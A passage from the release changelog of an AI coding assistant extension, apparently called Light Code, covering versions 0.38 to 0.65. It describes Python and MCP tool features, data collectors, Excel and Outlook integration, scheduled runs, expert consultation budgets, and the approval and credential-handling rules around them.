  go to any provider you have configured, the expert included.

  Every role has a system prompt you can read and edit, because a role is mostly its
  prompt — the difference between a useful reviewer and a flattering one is a few
  sentences about what to look for. An edited prompt is stored only when it differs
  from the default, so improvements to the defaults still reach you.

  A checkbox says whether what consultations cost is worth managing. With it off
  there is no budget shown at all, because only a Claude consultation reports a
  price and a cap over an unmetered gateway would look like protection without being
  any.

  Junior mode is now Agent team. The assistant consults specialists on its own
  without being asked, and the judgement it uses about when that is worth it is
  editable in the same tab — the list of who exists is added automatically, so
  editing the advice never leaves it naming somebody who is no longer assigned.

  Each role gets a colour in Appearance, for the reason the expert had one: a review
  and a test plan arriving in the same colour are two voices presented as one.

## 0.65.0

### Minor Changes

- Give every Python tool the same environment variables

  A tool that reaches an internal system has to be told where it is and who is asking,
  and until now the only place to put that was the tool's own source — which lands in
  the workspace, gets committed, and has to be changed in every tool at once.

  Settings → Python now has an Environment variables list. Whatever is declared there is
  applied to every Python tool, every time one runs. A value can be marked secret, in
  which case it is kept in secret storage and never written to the config file.

  Saving restarts the worker, so a change applies to the next call rather than the next
  window. A variable marked secret with nothing stored behind it is named in the tab,
  instead of surfacing later as a credential error inside somebody's tool.

## 0.64.0

### Minor Changes

- `create_collector_tool` and `check_collector`, because a collector was being written as an
  ordinary Python tool and only failing at sync time.

  The model had the contract in its prompt and still reached for `create_python_tool`, which is the
  same failure this project already fixed one level up — a capability that has to be inferred is one
  that sometimes is not. So the contract gets a tool whose name is the job, and that tool **runs
  what it wrote** before saving it: the wrong shape is refused at creation, with the real error, not
  discovered by an unattended sync days later and attributed to the dataset.

  `check_collector` does the same for a tool that already exists — it runs it, says what came back
  in the terms the contract is written in, and shows the shape it should have returned. It changes
  nothing; fixing is an ordinary `update_python_tool` edit.

  Clear on a dataset was also disabled whenever no records had been collected — which is exactly
  when a failing sync leaves you wanting it. Clicking it did nothing and said nothing.

## 0.63.1

### Patch Changes

- A configured virtualenv was erased whenever Python settings were saved.

  The Python tab collected `venvPath` and the panel never put it in the message — so the field had
  never worked — and the host wrote the whole `python` block from what arrived, which erased
  whatever was in config. Saving anything at all from that tab lost the setting. Both halves are
  fixed: every field is sent, empty included, and the host merges rather than replaces. A field the
  form does not send is kept; a field it sends empty is removed. `interpreterPath` is now editable
  there too.

  Collectors are also more robust. The contract only reached the model once a dataset existed —
  backwards, since you need it to write the _first_ one — and it now arrives whenever tools can be
  written, with a worked example. The parser accepts every shape with one sensible reading (a list
  under any obvious noun, a lone dict, JSON returned as a string, `key` for `id`, a timestamp in
  seconds) and refuses the rest by name, quoting the keys the offending item actually had.

## 0.63.0

### Minor Changes

- A Python tool can call other Python tools and MCP tools.

  `import light_code` then `light_code.call_tool("py__other", x=1)`, or an MCP tool by its namespaced
  name. The reachable set is exactly that — deliberately. A tool body is model-authored, which §13
  calls the sharpest surface in the project, so approving one tool must not silently grant command
  execution, file editing, or the ability to author the next tool. Everything dangerous is excluded
  by construction rather than by a list somebody must remember to extend, and each nested call still
  goes through the ordinary approval gate, naming the tool that is asking.

  Absent in an unattended scheduled run, where nobody is there to approve one, and capped at four
  levels so a tool calling itself fails with a sentence rather than consuming the worker.

## 0.62.2

### Patch Changes

- The collector picker did not see a tool that had just been added.

  `postTools` was pushed on every way the catalogue can change — a Python tool created, an MCP server
  connecting, `tools/list_changed` — and `postDatasetStatus` was not, so a collector written for a
  dataset was missing from the list that exists to choose it. It follows the same triggers now, and
  both the Tools tab and the collector picker have an explicit Refresh for what a push cannot cover:
  a tool file edited outside the editor, and the ordinary need to confirm rather than assume.

## 0.62.1

### Patch Changes

- A dataset can be pointed at a vector store, the way indexed mail can.

  `storeId` was in the schema and honoured by the sync from the start, but there was no way to set
  it — so every dataset went to the default with no way to say otherwise. Each one now has its own
  picker, per dataset rather than one setting for all of them: unlike mail there can be several at
  once with different answers, and a corpus you collected yourself is often the one you least want
  on a cluster your team shares.

## 0.62.0

### Minor Changes

- The launch link's ten seconds is configurable, and a lapsed one no longer costs a restart.

  `--handoff-seconds <n>` raises the window (default 10, max 600). Ten suits a browser that opens
  itself and is far too short when the URL has to be carried by hand. And if it does lapse, a fresh
  link is printed to the terminal rather than leaving the only way back as stopping the server and
  losing whatever was running — it goes to the terminal the first one was printed to, so it reaches
  nobody it had not already reached. A token that does not _match_ still gets nothing.

  Adds a `header` auth type, for a gateway that authenticates on a header it expects rather than on
  an API key. Several headers, each with an optional prefix. Values are references, never literals:
  typed in, they go to secure storage and the profile keeps a pointer, because a profile lives in
  the config file and a credential must not; written as `env:API_TOKEN`, the credential stays
  wherever the launching process put it.

## 0.61.1

### Patch Changes

- The collector picker listed only built-in tools, and it now searches.

  It filtered on the tool's permission group, and a Python tool is registered as `command` because
  it runs code — so `read` held nothing but the built-in readers. Selected by what a tool _is_ now:
  the `py__` prefix, or the MCP group. The picker has a search box and groups Python tools above
  MCP ones, since forty tools from a server would otherwise bury your own collector.

  The schedule is a number and a unit rather than five fixed choices, so "every 90 minutes" and
  "every 3 days" are both sayable, with "only when I ask" as a separate checkbox. And a failed sync
  is now shown as a failure — coloured, dated, and saying the records are no longer being kept
  current — rather than as another line of grey text beside an unchanged record count.

## 0.61.0

### Minor Changes

- Custom data: corpora you collect yourself, in a tab of their own.

  The data most worth the assistant knowing is rarely on disk — it is in a ticketing system, a wiki,
  a database, an internal API, reachable only through something that knows how your organisation
  authenticates. So point at a tool that returns records and Light Code does the rest: embedding
  them, keeping them current, and searching them with `search_data`.

  The collector is an ordinary Python tool **or an MCP tool you already have** — one function
  signature rather than a connector per system. You do not have to write it: the assistant has the
  contract in its prompt and will offer one for you to approve.

  Each dataset has its own schedule, including "only when I ask" — which is the default for a new
  one and the right answer for a source that is expensive or only changes when somebody does
  something. Clear, rebuild, a retention window, a progress bar with Stop, and a trial search are
  all there. A collector that returns everything each run does not duplicate the corpus and does not
  re-embed what has not changed, which is what makes the simple collector the right one to write.

## 0.60.0

### Minor Changes

- A token-fetching script is configured in the Providers tab, not by hand-editing a config file.

  "Token from a script" in the authentication picker: point at a `.py` file, optionally name the
  interpreter and any arguments, and Test Connection runs it and reports what came back. Advanced
  fields cover JSON output, expiry and headers.

  The form is a shape over the same `tokenCommand` it always wrote — the mode is derived from the
  stored argv rather than remembered separately, so a hand-written `python -c "..."` opens as raw
  argv and saves back unchanged rather than being rewritten into something the friendly form can
  represent. On a shared server a personal profile cannot configure one: it would run as the
  account the server runs as.

## 0.59.2

### Patch Changes

- Picks up the shared core changes made for the Node host: an API key may be written as
  `env:API_TOKEN` and read from the process environment, and Python works against a bare interpreter
  when uv is absent. Neither is Node-specific in the code, so the extension gets both rather than
  letting the two bundles drift.

## 0.59.1

### Patch Changes

- A chart drawn during a conversation showed as nothing.

  The transcript derived charts from the stored messages, and the live turn posted an ordinary tool
  call — so `show_chart` rendered as a collapsed "show_chart ran" block while the turn was running,
  and only became a picture after a reload. Both halves were individually correct, which is the
  shape that keeps costing this project: one fact decided in two places. `chartFromToolCall` is now
  the single owner, and a test reads the bridge to make sure the live path keeps asking it.

## 0.59.0

### Minor Changes

- Charts in the conversation, and exact counts to draw them from.

  `show_chart` draws bar, stacked bar, grouped bar, line, multi-line and pie — hand-written SVG, no
  library, since the webview bundles every byte it serves. A series that does not line up with its
  categories is refused rather than padded: a chart drawn from misaligned data looks correct and is
  not, and nobody checks a chart against its figures. Every point can carry `detail` — the subjects
  counted, the rows measured — so a bar reading 14 can answer "which fourteen?", and every chart
  offers the numbers it was drawn from.

  `mail_stats` counts indexed mail into buckets — per folder, day, hour, sender or status, with an
  optional second dimension for a stacked bar — and can read a labelled number out of alerts and
  track it, or its day-on-day movement, over time. It returns the shape `show_chart` wants, detail
  included. A Python tool returning the same shape charts the same way.

## 0.58.0

### Minor Changes

- Mail searches can be narrowed step by step, and each tab's trial search shows only its own result.

  `search_mail` takes `within` — the ids from an earlier search — plus `subject`, `sender`,
  `contains`, `exclude`, `before` and `after`. Narrowing by re-running a broader search is not the
  same operation: semantic ranking reorders the population, so the "narrowed" answer can contain
  things the first pass never showed. `within` fixes the population, so a refinement is a genuine
  subset and can be repeated until the list is right; `idsOnly` keeps each step cheap. A date that
  cannot be parsed is refused rather than silently ignored.

  The trial search result was one piece of state rendered by three panels, so a mail search appeared
  under Skills and Tools as well. Each result now carries its target, and there is a Clear button.

## 0.57.1

### Patch Changes

- Folders whose name contains a forward slash were never indexed.

  An Outlook folder may be called `Prod/Test`. The path splitter treated both separators as
  separators, so that single folder became two path segments, resolved to nothing, and the harvest
  skipped it in silence — whole subtrees missing with nothing anywhere saying so. Backslash is now
  tried first, which cannot misread a name; the forgiving reading is kept as a fallback for a path
  typed by hand. Folders that cannot be opened are named in the status line instead of being
  swallowed.

## 0.57.0

### Minor Changes

- A search box on every index, a folder tree that starts collapsed, and folder paths that accept
  either separator.

  An index is invisible: "it found nothing", "nothing is indexed" and "the embedding model is
  wrong" all look identical from the chat. The hand-run search existed for the codebase and tool
  documentation but only in the Search tab; it is now on the Outlook, Skills and Tools tabs too,
  mail included, running the real tool so it shows exactly what the assistant would get. Mail hits
  carry their received time. Also: `Inbox/Alerts` used to match nothing at all, because Outlook
  stores backslashes and the filter compared literally.

## 0.56.0

### Minor Changes

- Mail search stops answering the wrong question quietly.

  A query with no embedding model configured was silently dropped, so "has this been mentioned
  before" returned the newest twenty messages in the index — a well-formed answer with nothing to
  do with what was asked. It now matches on words and says so, and a genuine absence is reported as
  one. Adds `mail_coverage`, so the assistant can tell which folders are indexed and how far back
  before concluding something is not in your mail, and `open_email` takes several ids at once.
  Every mail result now states what the index does not hold: colours, images, and anything past the
  opening of a long message. Settings section headings follow the accent colour.

## 0.55.0

### Minor Changes

- Every index can now be cleared and rebuilt, with a progress bar, and the newest mail actually
  gets indexed.

  The harvest sorted before restricting, and `Restrict` returns a new collection that does not
  carry the sort — so the batch limit cut an arbitrary order and the recent mail was what went
  missing. One folder could also consume the whole batch, starving every folder after it. Adds a
  "re-read the last N days" repair that replaces what is already held, clear and reindex for mail,
  clear for the codebase and documentation indexes, publish progress and an "unpublish" for team
  skills, a collapsible folder tree, and the tool-documentation index button back in the MCP tab.
  The assistant is now told to answer email questions from the index and to search live Outlook
  only when asked.

## 0.54.1

### Patch Changes

- Four fixes from real use.

  The team skills alias saved to disk and the panel never heard: the embedder message was unpacked
  field by field and dropped the two alias fields, so "Save this name" appeared to do nothing and
  "Send my skills to the team" stayed disabled. The tool documentation index was hidden whenever the
  dispatcher was off rather than disabled with a reason. "Reindex skills" sat below every skill and
  both folder editors, off the bottom of the panel. And the Outlook folder tree was missing its top
  level entirely, because the walk emitted a mailbox's children but never the mailbox.

## 0.54.0

### Minor Changes

- Settings reorganised. Outlook mail indexing has its own tab, with folders picked from a tree of
  your real mailbox instead of typed, an include-subfolders option, a progress bar and a Stop button.
  Tool documentation indexing moved from MCP to Tools, so each index has exactly one place. Team
  skills moved to the top of the Skills tab and its buttons are named for what they do.

  The assistant now checks this workspace's skills before it plans or answers, and only searches
  team skills when asked.

  Fixed: the team index alias could not be saved because the button was labelled "Save embedder" and
  sat several fields away. It has its own Save beside it now.

## 0.53.2

### Patch Changes

- Mail folders are added one at a time with an Add button that checks the folder exists in Outlook
  first, and lists what has been added below with a remove button on each. A mistyped folder is
  refused immediately, with near matches offered, rather than being accepted and quietly indexing
  nothing.

  Folder paths now accept either slash and do not need the mailbox name, so Inbox\Alerts works.
  Previously only the full store-rooted backslash form resolved, which meant the examples the
  product itself showed matched nothing.

  Fixed: the team index alias could only be attached after saving, but the Attach button appeared as
  soon as you typed one - clicking it said to set an alias you had just set. It is now disabled until
  saved, and says why.

## 0.53.1

### Patch Changes

- Excel: finds every running Excel, not just one. A workbook opened from mail, in Protected View, or
  in a second Excel window lives in a separate process and was previously invisible - asking about a
  spreadsheet on screen could be answered with "not open".

  Excel: survives being busy. While a cell is open for editing Excel refuses every automation call;
  that is now retried briefly, and if it persists the message says a cell is being edited and to
  press Escape, rather than showing a raw COM error.

  New: excel_diagnose reports why Excel tools are failing - how many instances are running, which
  can be reached, whether one is busy, and whether macros are accessible.

  The vector store for indexed mail can now be chosen in Settings instead of only in the config file.

## 0.53.0

### Minor Changes

- Mail indexing. Point it at Outlook folders and it keeps them indexed automatically, so you can
  ask "any alerts in the last six hours", "does this one happen every day around the same time" and
  "was a similar one sent last week on the same day". Times and subjects are kept exactly, so those
  answers are counted rather than estimated. Retention is in months and pruning is a button. The
  assistant can open a message in Outlook when you ask. Off by default, Windows only.

  Team skills. Publish your skills to a shared collection and search what colleagues have taught
  theirs. Writing a skill whose name a colleague already uses now tells you, and says who, without
  stopping you.

  Schedule a prompt from the chat: describe the job, tick which tools it may use from a filterable
  list, set the cadence in a form, then approve the whole thing before it is created.

  Forms gained a multi-select field with a search box, for picking from long lists.

- e5b2048: Team-wide codebase search. Set a team index alias in Settings -> Search and everyone on the team
  can search each other's indexed projects with search_codebase scope:"team", while still writing to
  their own index. Results from someone else are marked as not being in your workspace, checked
  against the disk rather than assumed, so the assistant does not try to open files that are not
  there. An existing index can be attached to the alias without re-indexing.

  Each kind of corpus can now go to a different vector store, so team code can live in a shared
  cluster while other indexes stay local.

  Fixed: opening an older conversation now scrolls to the newest message instead of the oldest, and
  the reply follows as it streams unless you have scrolled up.

  Fixed: create_python_tool was hidden behind the tool dispatcher, so asking for a tool sometimes
  produced a plain .py file in the workspace root instead. It is always offered now.

## 0.52.1

### Patch Changes

- Fixed "not permitted" when reading a file from a network share. Windows often refuses to _resolve_
  a path on a share even where reading it is allowed, and that refusal was escaping as a raw error
  instead of asking whether the folder could be read. You now get the usual prompt, and the folder
  can be allowed permanently under Settings -> Approvals -> Folders it may read.

## 0.52.0

### Minor Changes

- Excel: fixed "there is no open session" being reported while a workbook was open. Excel does not
  reliably register its Application object with Windows, so a running Excel is now found through the
  open workbook instead. A failed connection also says which cause is likely rather than always
  telling you to open Excel first.

  New: `excel_open_workbook` opens a workbook by full path, starting Excel if it is not running. It
  opens read-only and with macros disabled, so investigating a file changes nothing and runs nothing.

## 0.51.0

### Minor Changes

- Excel: tracing a cell now follows blocks rather than individual cells, so investigating a formula
  over a large range finishes in about a second instead of timing out. A range feeding a formula is
  summarised — how many cells, how many numeric, and which cells are in error by address — which is
  usually the answer being looked for. Cross-sheet range references are followed too; previously only
  single-cell cross-sheet references were.

## 0.50.0

### Minor Changes

- Every tool can have its own timeout, and every tool is actually held to one.

  Settings → Tools now has a timeout box on each tool's row — built-in, MCP, Python, Excel and
  Outlook alike. It shows the number that will actually apply, and colours it only when that number
  came from the tool itself, so "120 because the server says so" and "120 because I set it here" are
  visibly different states.

  The limit is enforced in the agent loop rather than by each kind of tool. That is what makes it
  universal: a built-in tool had no timeout at all before, and anything added later would have had
  none either. It **aborts the tool's signal** rather than just giving up on the wait — walking away
  leaves ripgrep still scanning and the command still writing files — and what cannot be cancelled
  is at least bounded, with a result that says the work has not been undone rather than implying it
  has.

  Resolution is most-specific-first: the tool's own limit, then its server's, then the global one.
  An MCP tool's limit stays inside its server's entry, where a config pasted from another client
  puts it; everything else goes to a single store. One box either way.

## 0.49.0

### Minor Changes

- Excel reads stop timing out, and one timeout setting covers every tool.

  Reading a range asked each cell for its address, text, formula and value — four cross-process
  calls per cell. Measured against a real workbook: 400 cells took 2.2 seconds, while fetching the
  same block as array properties took 7 milliseconds. **315 times slower**, and at the cell cap it
  ran past the timeout entirely. It was reported as Excel timing out and "might be busy"; Excel was
  neither, it was being asked eight thousand questions one at a time. 720 cells now take 197ms.

  `Text` — the formatted string you see in the cell — has no array equivalent, so it is still read
  per cell for a small range and derived from the value beyond one. The result says which happened,
  because a currency column quietly losing its currency is worth being told about rather than
  noticing later.

  There is also now a single **tool timeout** in Settings → Tools, applying to MCP servers, Python
  tools and the Excel and Outlook tools alike, and to anything added later. It is a fallback: a
  timeout set on a particular tool or server still wins. "Everything on this machine is slow" is a
  property of the environment rather than of any one tool, and until now the only way to say it was
  to set the same number in three separate places.

## 0.48.1

### Patch Changes

- The browser UI can be told to be dark, rather than only inferring it.

  Dark mode existed and followed `prefers-color-scheme` — which follows the **browser's** appearance
  setting, not the operating system's. A corporate Edge pinned to light therefore shows a light UI
  on a dark Windows, with no way to change it and no clue why. Reported from exactly that situation.

  Appearance now offers System, Light and Dark in the browser, remembered in config and mirrored to
  local storage so a reload paints correctly on the first frame instead of flashing light while the
  connection opens. The choice is absent inside VS Code, where the editor's theme is the answer and
  a second control would fight it.

  Fixing it turned up the recurring fault again: `settings` was constructed in two places and they
  had already drifted, so the theme was written to disk and reported back as unset. There is one
  constructor now, as there is for host capabilities and the expert message.

## 0.48.0

### Minor Changes

- Per-project settings can now actually be set, not only hand-edited.

  The previous release added the mechanism and nothing that could reach it — which from the outside
  is the same as not having it. Each search connection now has a **Use in this project** button
  beside **Use in chat**, and the Search tab shows what this project has chosen for itself with a
  way to go back to your defaults.

  Two buttons rather than a button and a checkbox: "use this" and "use this here" are two different
  acts, and a checkbox that silently changes what a neighbouring button does is the kind of control
  people get wrong once and then distrust.

  What this project has overridden is listed rather than implied. A value that quietly differs here
  from everywhere else, with nothing saying so, leaves someone wondering why the same product
  behaves differently in two folders — and a setting that cannot be seen cannot be undone.

## 0.47.0

### Minor Changes

- 6c193e2: Settings can differ per project, without a repository being able to set them.

  Opening a second codebase on one machine meant it shared the first one's vector store, model,
  Python environment and read roots. Those are user-scope-only under invariant 5 — but that rule is
  about **who writes a value**, not about whether it may vary by project. `approvals` has always
  made exactly that split: scoped per workspace, stored user-side, keyed by path. This generalises
  it.

  A project may now differ on: which model answers, which model writes tool source, which vector
  store it indexes into, its mode, its step cap, its documentation index, its embedder index name,
  its Python paths, its read roots and `@` exclusions, and its skill folders. Everything else —
  provider list, credentials, TLS, the Office toggles, the expert — stays machine-wide, deliberately,
  and the list is an allow list so a key added later defaults to global rather than silently gaining
  a dimension nobody designed.

  **Schedules are now bound to the project they were written in.** They were a single global list,
  so a schedule written against one codebase fired against whichever happened to be open — running
  its prompt, with its granted tools, against the wrong repository. For a schedule granted editing
  that is not a scoping gap but a hazard. Schedules written before this keep firing anywhere, since
  silently binding them to whatever was open at upgrade time would have stopped them with no
  explanation.

- Scheduled runs write reports that survive the notification, and cannot run twice at once.

  A run that produced findings put them in a notification and an in-memory document. Both are gone
  by morning — which is precisely when an unattended run gets read — so the report now goes to a
  file, the toast offers to open that file, and the run log in the Schedules tab keeps a **Report**
  button pointing at it. Unattended runs are also told to use it: put the findings in `details` as
  Markdown, and make the one-line message say what happened rather than that something happened,
  because that line is all that appears on screen.

  **A schedule can no longer run twice because two windows are open.** Each window has its own
  timer and its own view of a schedule being due, so on one project both would run it, at the same
  moment, against the same files. A run now claims its schedule first, with a file created
  exclusively — one atomic filesystem operation, so two windows racing cannot both win. A claim
  left behind by a window that crashed is taken over after an hour: a nightly job that stops
  silently for ever is a worse failure than an occasional double run. Pressing Run by hand is never
  blocked, since that is an instruction from someone who can see what they are doing.

## 0.46.0

### Minor Changes

- A timeout per MCP tool, not just per server.

  A server's timeout is one number for everything it exposes, which is the wrong shape for the
  usual server: twenty quick lookups and one report that takes four minutes. Raising the
  server-wide limit to suit the slow one means a genuinely hung quick call now hangs for four
  minutes too — the limit stops doing the job it was there for.

  Each tool in the MCP tab has its own box beside its Always/Ask/Never control. Blank means the
  server's timeout, which means nothing changes unless you set one. Most specific wins: the
  tool's own limit, then the server's, then the SDK's default.

  Keyed by the bare tool name, matching `disabledTools`, so both halves of a server's per-tool
  configuration are keyed the same way and a namespaced name pasted in does not silently fail to
  match. The value is committed on blur rather than per keystroke — typing "120" would otherwise
  save 1, then 12, then 120, and the middle ones are real settings that briefly applied.

## 0.45.0

### Minor Changes

- Emails keep their colours.

  `MailItem.Body` is the plain-text rendering and discards every bit of formatting — which in work
  email is frequently the message itself. The red line is the failure, the highlighted cell is the
  one that changed, the struck-through row is the one to ignore. Flattened, they all read the same
  and there is no way to tell which one the sender was pointing at.

  Handing over the HTML instead would have been worse: an Outlook body is thousands of tokens of
  conditional comments, `mso-` declarations and nested layout tables, and the text would drown in
  it. So the text is extracted as text and formatting is added back **only where it departs from
  the default** — `[red: FAILED]`, `[highlight yellow: 42]`, bold, struck through. An ordinary
  message reads exactly as it did before; one that used colour to mean something now says so, and
  the colours used are listed once at the top so the notation explains itself.

  Colours are named rather than left as hex, matched on the worst channel rather than summed
  distance — the first version called a brown "grey", and naming a colour something it plainly is
  not defeats the point.

## 0.44.3

### Patch Changes

- Outlook folder listing no longer times out on a corporate mailbox, and separate reindex buttons.

  Reported from real use: `outlook_folders` failed twice, and the assistant confidently
  explained that Outlook must be showing a dialog — which it was not. The cause was the previous
  release's recursive walk reading each folder's item count. On a cached mailbox that is instant;
  on Exchange in online mode it is a server round trip _per folder_, and a few hundred folders
  runs past the timeout. Counts are now opt-in, the walk goes two levels by default, and it is
  capped and says so when it truncates.

  The timeout message offered a guess as fact. It now lists causes in order of likelihood, leads
  with the one that actually happened, and tells the assistant not to claim a dialog is open
  unless the user can see one. A confident wrong diagnosis costs someone a search as well as the
  failure.

  Tools and skills can also be reindexed separately, from where each of them changes: the Skills
  tab reindexes skills, the MCP tab reindexes tool documentation, and the Search tab does either
  or both. A partial run sweeps only its own kind — without that, reindexing tools would have
  deleted every skill in the store, silently.

## 0.44.2

### Patch Changes

- The expert budget is in the header in every mode, not only Junior.

  `ask_expert` is in the read group, so Code mode can consult and can spend — but the ceiling
  appeared only in Junior mode, or elsewhere once money had already gone. That was the wrong way
  round: it was hidden precisely while it was still worth setting, and became visible only after
  the first consultation had run under whatever default happened to apply.

  It starts from the limit saved in the Expert tab, and changing it in the header saves it as the
  new default, so the two agree rather than drifting.

## 0.44.1

### Patch Changes

- Telling the assistant which VBA line fails now actually helps it.

  `excel_read_macro` returned an unnumbered blob, so "it fails on line 47" meant the model had
  to count lines — which it does badly, and being confidently wrong about _which_ line failed is
  worse than not knowing. The source comes back numbered, in the VBA editor's own numbering, and
  `aroundLine` shows that part of the module with the line marked. A line past the end of the
  module says so, because that usually means the failure is in a different one.

  `excel_check_macro` takes `aroundLine` too: it quotes the line back — so a numbering mismatch
  is visible at once — and lists findings nearest it first. Ranked rather than filtered, because
  the cause is often nowhere near the symptom: a swallowed error thirty lines earlier is exactly
  the sort of thing that makes a later line fail quietly.

## 0.44.0

### Minor Changes

- VBA debugging, with nothing changed unless you approve it.

  `excel_check_macro` reads a module for the faults visible without running it — missing
  `Option Explicit`, an `On Error Resume Next` that never gets turned off, unclosed blocks,
  error handlers jumping to labels that do not exist, and references to sheets the workbook no
  longer has. It changes nothing and reports _every_ fault it finds rather than stopping at the
  first, which is what running does. A renamed tab is the commonest way a working macro starts
  failing, and VBA's own error for it — "subscript out of range" — names nothing at all.

  `excel_evaluate` works out what a formula would return, in the workbook's own context, without
  writing it into any cell. Testing a fix by putting it in a spare cell is a modification nobody
  asked for.

  `excel_run_macro` executes a macro and reports its result or the VBA error, and can snapshot a
  range before and after to show exactly which cells moved. It always asks first — no
  auto-approve setting reaches it, and it is never available to a scheduled run — and the prompt
  shows **the source that will actually run**, not the macro's name, because "run DoTheThing"
  tells you nothing about what you are agreeing to.

  What this cannot do, stated plainly: COM cannot drive the VBA debugger, so there are no
  breakpoints, no stepping, and no reading of locals while stopped.

  Two faults found by running it against real Excel rather than reasoning about it. An Excel
  error value arrives over COM as a signed integer — `#N/A` is -2146826246 — which reads as a
  number a formula produced; those are translated back now. And with the Trust Center setting
  off, `VBProject` returns null rather than throwing, so every caller was reporting "this
  workbook contains no VBA modules" when the truth was that access was blocked. It now names
  the exact setting to change.

## 0.43.0

### Minor Changes

- Tool calls say what they are for, and the standing-instructions skill has a home in the UI.

  The transcript showed a bare tool name and nothing else — a list of verbs with no account of
  what any of them was for. Assistant text alongside a tool call would have carried that, but
  most models emit none, and asking for prose beforehand fails in exactly the cases where it
  matters. Every tool now advertises an optional `why`: one sentence, shown beside the name in
  the collapsed row. It is added in one place so built-ins, MCP servers and Python tools all
  get it identically, and stripped before the tool runs, so a server never sees a property it
  did not declare.

  A side effect worth knowing: `why` is a fixed cost per _advertised_ tool, so hiding tools now
  saves that cost too and the dispatcher pays for itself on smaller catalogues than before.
  The test that measured the old break-even records the change rather than being re-baselined.

  The `always: true` skill shipped without any way to see or create one, which made a feature
  paid for on every request invisible and hand-edit-only. The Skills tab now names the skill
  that is included in every session, or offers to create it from a template with the frontmatter
  already correct.

## 0.42.1

### Patch Changes

- Outlook: sub-folders are listable, and "the last two hours" is one argument.

  Folder listing stopped at the top level, so a message filed under `Inbox\Projects\Acme` was
  reachable by path but impossible to _discover_ — the tool could already walk a nested path,
  nothing would ever show you one existed. It now walks the tree, indented by depth, with the
  full path on every line, because a nested name on its own is not something you can pass back.

  `outlook_search` takes `withinMinutes`, which is how people actually ask: 50 for the last
  fifty minutes, 120 for two hours. It is computed against this machine's clock — the clock
  Outlook stamped the mail with — and wins over an absolute `since` when both are given.

## 0.42.0

### Minor Changes

- Excel and Outlook, opt-in and off by default.

  The assistant can attach to the Office applications **already running** on this machine —
  not to a file on disk, which is the point: the question people have is about the workbook
  they are looking at, with unsaved edits, mid-investigation.

  Excel: list the open workbooks, read cells with their values and formulas, read or replace
  VBA modules, and **trace a cell back to what produces it** — following the formula chain
  across sheets until it reaches raw input, which is how you find the cell that is actually
  zero behind a `#DIV/0!` three sheets away.

  Outlook: search and read mail. Read-only — nothing can send, reply, delete or move.

  Windows only, because it uses COM to attach to a live application and that exists nowhere
  else; the tools are absent on other platforms rather than present and failing. Nothing is
  started, spawned or read until one of the two toggles is switched on in Settings → Tools,
  and neither can be enabled by a workspace: the setting is user-scope only, since a
  repository able to set it would read your mail the moment you opened the folder.

  Neither will _launch_ an application that is closed. Starting Outlook from COM takes a
  minute and can put a profile dialog on screen where nobody is expecting one, so it says to
  open it instead. Replacing a macro always asks and shows the code — it is code that runs on
  your machine as you — and the workbook is left unsaved so you can run it before keeping it.

## 0.41.0

### Minor Changes

- Five fixes from daily use, and three things that were missing.

  **The `@` picker was asking the wrong question.** A glob's `*` does not cross a path
  separator, so typing `src/api` matched almost nothing — the picker went emptiest exactly
  when you were being most specific. It now globs the last segment and judges the whole path
  in code, matching letters in order rather than as a contiguous run, so `mrank` finds
  `mentionRanking.ts`.

  **The mention highlight moved out of the input.** Painting colour inside the box meant two
  independently laid-out layers over each other, and they stopped agreeing: the caret sat
  behind the last character typed. Mentions are listed as chips under the message instead —
  nothing there can touch the caret, and a long prompt's attachments are still countable at
  a glance.

  **A skill added by hand appears immediately.** The watcher could not watch a folder that
  did not exist yet, which is exactly the moment a first skill is added; the parent is
  watched too now.

  **The expert budget set from the chat header is kept.** It expired with the conversation,
  which read as the setting being forgotten.

  **Editing MCP servers as JSON works, and gained a timeout.** Unknown keys were silently
  dropped, so a pasted `timeout` vanished and the save appeared to do nothing. There is now a
  real per-server timeout — in the form and in the config — and anything else dropped is
  reported rather than discarded in silence.

  **Junior mode consults on its own.** The guidance said "consult once, at the start", which
  a capable model reads as permission to decide it does not need to. Consulting is now the
  default action with the exceptions named, so the mode stops behaving like Code mode with a
  larger bill.

  **`recall_expert_advice`** returns advice already given in this task, free, so a plan lost
  to an error is recovered rather than bought twice.

  **A skill marked `always: true` in its frontmatter goes into every session in full** — the
  standing instructions a workspace wants followed without being asked.

  **`list_files` and `search_files` can reach ignored folders.** Both go through ripgrep,
  which honours `.gitignore`, so `.venv` came back empty with no hint that a rule had been
  applied. `includeIgnored` reaches in, and an empty result now says why it might be empty.

## 0.40.0

### Minor Changes

- The Expert tab shows what Junior mode has avoided — today, over thirty days, and all time.

  Every figure is a floor rather than an estimate, and the panel says so. Two things are
  counted, both priced from the measurement taken on this machine rather than from published
  rates: turns the cheap model handled alone, each priced at the cheapest an expert turn can
  possibly be, and cold starts that resuming a live session avoided.

  What is deliberately not counted is what the strong model would have charged to do the work
  itself — nothing can know that, so no multiplier is applied. The working is on the page,
  because a number about money whose derivation is hidden is one nobody can check.

  Before a consultation has been priced the panel shows a dash, not a zero: with nothing
  measured the honest answer is "unknown", where zero would read as "this saved you nothing".

## 0.39.0

### Minor Changes

- Scheduled runs can find out what exists, and whether they may use it.

  A schedule's tools are an allowlist, which left an unattended run unable to look anything up.
  Looking things up is
  now always available: searching the documentation, the dispatcher itself, and re-reading a
  result this same run had truncated. None of those reaches the workspace, the network or a
  process, so nothing is widened by it — the inner call a dispatched tool stands for is still
  checked against the allowlist exactly as if it had been named.

  A search result for a tool the run may not call now says so, rather than leaving it to find
  out by being refused. It can report what it needed and who should tick it.

  Schedules can also search for skills, unless the schedule named a specific set — in which
  case listing them is how that choice is honoured.

## 0.38.0

### Minor Changes

- A form the assistant can ask with, and the config file no longer corrupts.

  The assistant can now ask for structured input instead of a sentence: string, number, yes/no
  and one-of-a-set fields, rendered as ordinary controls in the transcript. The turn continues
  with the answers, so it does not have to describe four values in prose and read them back out
  of prose — the step where the wrong value looks exactly like the right one. Available to
  anything the assistant is doing, not only to skills, and it grants nothing: acting on what it
  learns still goes through approval.

  **Settings could be destroyed by an ordinary save.** The config file was written straight over
  itself and read-modify-written without serialising, so two saves at once could lose one of them
  or leave the file half-written — after which every read failed and the provider, the approvals
  and the expert all appeared to vanish at once, repairable only by editing JSON by hand. Writes
  are now atomic, saves are serialised, and a file that will not parse is restored from the last
  good copy with the damaged one kept beside it.

  Skills kept as a folder with `SKILL.md` inside — the layout Claude uses — are now loaded, where
  before a whole folder of them was invisible with no error to notice.

  The `@` picker asked the file index for thirty matches and showed those thirty, so in a large
  repository the truncation decided what you saw rather than the query. It now searches widely and
  ranks: a file named for what you typed comes before files merely inside a folder of that name.
  Mentions are also coloured in the composer, so the attachments in a long prompt can be counted
  at a glance.

